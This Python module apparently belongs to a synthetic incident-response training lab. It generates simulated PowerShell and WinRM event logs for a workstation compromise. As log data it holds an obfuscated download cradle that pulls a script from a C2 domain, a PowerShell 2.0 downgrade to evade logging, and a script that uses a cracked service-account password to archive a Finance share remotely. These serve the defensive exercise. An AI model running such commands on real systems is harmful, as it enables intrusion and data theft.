"""WS-FIN-07, 18 November 2026, 08:30–10:10 UTC: the PowerShell slice used by module W6.

Script Block Logging was already on in W1 (4104). The same GPO that turned on command lines (CHG-4421, 08:59 UTC) also
turned on Module Logging for all modules, so 4103 appears only from then on. The slice shows three logs:
Microsoft-Windows-PowerShell/Operational (4103, 4104, 40961/40962), the classic "Windows PowerShell" log (400/403, whose
HostApplication field is the command line) and Microsoft-Windows-WinRM/Operational (6, the client side of remoting).

Around W1's attack (08:51–08:54) and the configuration manager inventory (09:08) the new activity is after W5's window:
at 10:06:58 the implant starts PowerShell 2.0 (a downgrade: no 4104 is written), and six seconds later 5.1 with a download
cradle. The downloaded script r.ps1 is never written to disk, but 4104 records it: it builds a credential for svc_backup
from the cracked password and, over PowerShell remoting, archives the Finance share on SRV-FS-01 into D:\\Backup.
Synthetic only: the .example host does not exist.
"""
from __future__ import annotations

from dataclasses import replace

from app.training.labdata import cds_corp as corp
from app.training.tracks.items import EventSet, WinLog
from app.training.tracks.windows.hostdata import (
    FQDN, LOGS_DIR, PS_COMMAND_LINE, PS_OPERATIONAL, SID_SYSTEM, WINDOWS_POWERSHELL, WINRM_OPERATIONAL, WS_FIN_07,
    _PS_EVENTS, engine_state, module_4103, ps_console, script_block, winrm_session)

_D = "2026-11-18T"
SYSTEM_USER = "NT AUTHORITY\\SYSTEM"
REMOTE = "SRV-FS-01.cdslab.example"
R_URL = f"http://{corp.C2_DOMAIN}/s/r.ps1"
ARCHIVE = r"D:\Backup\fin_q4.zip"

SPOOLER_APP = r"powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\ProgramData\CDS\IT\check-spooler.ps1"
CCM_SCRIPT = r"C:\Windows\CCM\SystemTemp\HardwareInventory.ps1"
CCM_APP = (r'"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -NoLogo -NonInteractive -NoProfile '
           f'-ExecutionPolicy Bypass -File "{CCM_SCRIPT}"')
CCM_TEXT = ("$cs = Get-CimInstance -ClassName Win32_ComputerSystem\n"
            "$os = Get-CimInstance -ClassName Win32_OperatingSystem\n"
            "[pscustomobject]@{ Name = $cs.Name; Model = $cs.Model; OS = $os.Caption; Build = $os.BuildNumber } |\n"
            "    Export-Clixml -Path 'C:\\Windows\\CCM\\Inventory\\Temp\\hw.xml'")

CRADLE = f"IEX (New-Object Net.WebClient).DownloadString('ht'+'tp://{corp.C2_DOMAIN}/s/r.ps1')"
V2_APP = f'powershell.exe -Version 2 -NoP -NonI -W Hidden -c "{CRADLE}"'
CRADLE_APP = f'powershell.exe -NoP -NonI -W Hidden -c "{CRADLE}"'
INNER = ("    Get-ChildItem -Path 'D:\\Shares\\Finance' -Recurse -Include *.xlsx, *.pdf |\n"
         f"        Compress-Archive -DestinationPath '{ARCHIVE}' -CompressionLevel Optimal")
R_SCRIPT = ("$pw = ConvertTo-SecureString 'Backup@2019' -AsPlainText -Force\n"
            "$cred = New-Object System.Management.Automation.PSCredential('CDSLAB\\svc_backup', $pw)\n"
            f"Invoke-Command -ComputerName {REMOTE} -Credential $cred -ScriptBlock {{\n{INNER}\n}}")

V2_PID, PS_PID, CCM_PID = 8196, 8212, 7412

_OPERATIONAL = (
    ps_console(3309, _D + "09:08:22.310Z", 40961, user=SYSTEM_USER, sid=SID_SYSTEM, pid=CCM_PID),
    ps_console(3310, _D + "09:08:22.402Z", 40962, user=SYSTEM_USER, sid=SID_SYSTEM, pid=CCM_PID),
    script_block(3311, _D + "09:08:22.655Z", CCM_TEXT, path=CCM_SCRIPT, level=5, user=SYSTEM_USER, sid=SID_SYSTEM, pid=CCM_PID),
    module_4103(3312, _D + "09:08:22.701Z", command="Get-CimInstance", bindings=(("ClassName", "Win32_ComputerSystem"),),
                host_app=CCM_APP, seq=14, script=CCM_SCRIPT, user=SYSTEM_USER, sid=SID_SYSTEM, pid=CCM_PID),
    module_4103(3313, _D + "09:08:22.958Z", command="Get-CimInstance", bindings=(("ClassName", "Win32_OperatingSystem"),),
                host_app=CCM_APP, seq=16, script=CCM_SCRIPT, user=SYSTEM_USER, sid=SID_SYSTEM, pid=CCM_PID),
    module_4103(3314, _D + "09:08:23.120Z", command="Export-Clixml",
                bindings=(("Path", "C:\\Windows\\CCM\\Inventory\\Temp\\hw.xml"), ("InputObject", "@{Name=WS-FIN-07; ...}")),
                host_app=CCM_APP, seq=18, script=CCM_SCRIPT, user=SYSTEM_USER, sid=SID_SYSTEM, pid=CCM_PID),
    # 10:06:58 the 2.0 engine writes nothing to PowerShell/Operational
    ps_console(3315, _D + "10:07:05.120Z", 40961, pid=PS_PID),
    ps_console(3316, _D + "10:07:05.330Z", 40962, pid=PS_PID),
    script_block(3317, _D + "10:07:05.512Z", CRADLE, level=3, pid=PS_PID),
    module_4103(3318, _D + "10:07:05.640Z", command="New-Object", bindings=(("TypeName", "Net.WebClient"),),
                host_app=CRADLE_APP, seq=12, pid=PS_PID),
    script_block(3319, _D + "10:07:06.218Z", R_SCRIPT, level=5, pid=PS_PID),
    module_4103(3320, _D + "10:07:06.240Z", command="Invoke-Expression", bindings=(("Command", R_SCRIPT),),
                host_app=CRADLE_APP, seq=14, pid=PS_PID),
    module_4103(3321, _D + "10:07:06.302Z", command="ConvertTo-SecureString",
                bindings=(("String", "Backup@2019"), ("AsPlainText", "True"), ("Force", "True")),
                host_app=CRADLE_APP, seq=16, pid=PS_PID),
    module_4103(3322, _D + "10:07:06.330Z", command="New-Object",
                bindings=(("TypeName", "System.Management.Automation.PSCredential"),
                          ("ArgumentList", "CDSLAB\\svc_backup, System.Security.SecureString")),
                host_app=CRADLE_APP, seq=18, pid=PS_PID),
    module_4103(3323, _D + "10:07:06.402Z", command="Invoke-Command",
                bindings=(("ComputerName", REMOTE), ("Credential", "System.Management.Automation.PSCredential"),
                          ("ScriptBlock", "\n" + INNER + "\n")),
                host_app=CRADLE_APP, seq=20, pid=PS_PID),
)

_CLASSIC = (
    engine_state(1812, _D + "08:35:12.010Z", 400, host_app=SPOOLER_APP, pid=2016),
    engine_state(1813, _D + "08:35:13.120Z", 403, host_app=SPOOLER_APP, pid=2016),
    engine_state(1814, _D + "08:51:02.900Z", 400, host_app=PS_COMMAND_LINE, pid=7996),
    engine_state(1815, _D + "08:54:59.012Z", 403, host_app=PS_COMMAND_LINE, pid=7996),
    engine_state(1816, _D + "09:08:22.300Z", 400, host_app=CCM_APP, pid=CCM_PID),
    engine_state(1817, _D + "09:08:31.490Z", 403, host_app=CCM_APP, pid=CCM_PID),
    engine_state(1818, _D + "10:06:58.441Z", 400, host_app=V2_APP, pid=V2_PID, engine="2.0"),
    engine_state(1819, _D + "10:06:59.017Z", 403, host_app=V2_APP, pid=V2_PID, engine="2.0"),
    engine_state(1820, _D + "10:07:05.100Z", 400, host_app=CRADLE_APP, pid=PS_PID),
    engine_state(1821, _D + "10:09:41.300Z", 403, host_app=CRADLE_APP, pid=PS_PID),
)

_WINRM = (winrm_session(512, _D + "10:07:06.415Z", target=REMOTE, pid=PS_PID),)

_LOGS = tuple(replace(g, records=2224, size_kb=4164) if g.name == PS_OPERATIONAL else g for g in WS_FIN_07.logs) + (
    WinLog(WINDOWS_POWERSHELL, "Applications and Services Logs", "Administrative", LOGS_DIR + r"\Windows PowerShell.evtx",
           15360, 1092, "overwrite", oldest="2026-10-20T05:40:02Z", records=1821),
    WinLog(WINRM_OPERATIONAL, "Applications and Services Logs", "Operational",
           LOGS_DIR + r"\Microsoft-Windows-WinRM%4Operational.evtx", 1028, 68, "overwrite",
           oldest="2026-11-02T07:12:40Z", records=512),
)

WS_FIN_07_POWERSHELL = EventSet(
    computer=FQDN, utc_offset=WS_FIN_07.utc_offset, tz_name=WS_FIN_07.tz_name, logs=_LOGS,
    events=tuple(sorted(_PS_EVENTS + _OPERATIONAL + _CLASSIC + _WINRM, key=lambda e: e.time)),
    note="WS-FIN-07, 18.11.2026, 08:30–10:10 UTC. Simulyator PowerShell/Operational, Windows PowerShell və "
         "WinRM/Operational loglarını göstərir. Script Block Logging W1-dən aktivdir; Module Logging (4103) 08:59-dan "
         "(CHG-4421).",
)
